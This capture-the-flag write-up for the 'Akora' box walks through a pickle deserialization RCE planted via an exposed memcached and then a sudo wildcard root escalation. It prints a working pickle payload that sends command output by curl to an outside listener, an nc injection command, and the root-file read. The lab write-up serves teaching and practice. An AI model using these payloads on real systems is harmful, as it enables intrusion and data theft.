## The box

Akora is a Flask app on 1337 with only two routes, / and /api/now, and a memcached instance exposed on 11211. The app reads a per-IP note from memcached with python-memcached, and values stored with flags=1 get unpickled on read. That is the whole RCE. Both flags.

## Pickle via memcached flags

The note key per IP is flask_cache_<ip>, written on first visit. The memcached set flags field is client controlled, so a raw pickle with an os.system payload stored with flags=1 executes on the next page render:

```bash
$ python3 -c "
import pickle, os
class RCE:
    def __reduce__(self):
        return (os.system, ('id | curl -s -X POST --data-binary @- http://10.10.0.186:8899/x',))
open('p.bin','wb').write(pickle.dumps(RCE()))
"
$ (printf 'set flask_cache_10.10.0.186 1 0 %d\r\n' "$(wc -c < p.bin)"; cat p.bin; printf '\r\n') | nc 10.10.0.186 11211
$ curl -s http://target:1337/
uid=1000(akora)
$ cat /home/akora/user.txt
nestcon{akora_user_6e97ec8c5028}
```

Details: the page renders the stored value as a bytes repr, flags=0 renders raw text, flags=1 unpickles, flags=2 coerces to int and 500s. /api/now is a decoy clock, there is no time gating anywhere, no cookies, identity is remote_addr only. The box reaches the operator IP directly, so exfil over HTTP to a local listener works.

## Root, the sudo wildcard

sudo -l shows (root) NOPASSWD: /usr/bin/python3 /opt/akora/*.py, and /opt/akora is owned by the akora user. Writing a script there and running it through the sudo rule is direct:

```bash
$ echo "import os; os.system('cat /root/root.txt > /tmp/rf; chmod 644 /tmp/rf')" > /opt/akora/x.py
$ sudo python3 /opt/akora/x.py
$ cat /tmp/rf
nestcon{akora_root_8bbd327895e1}
```
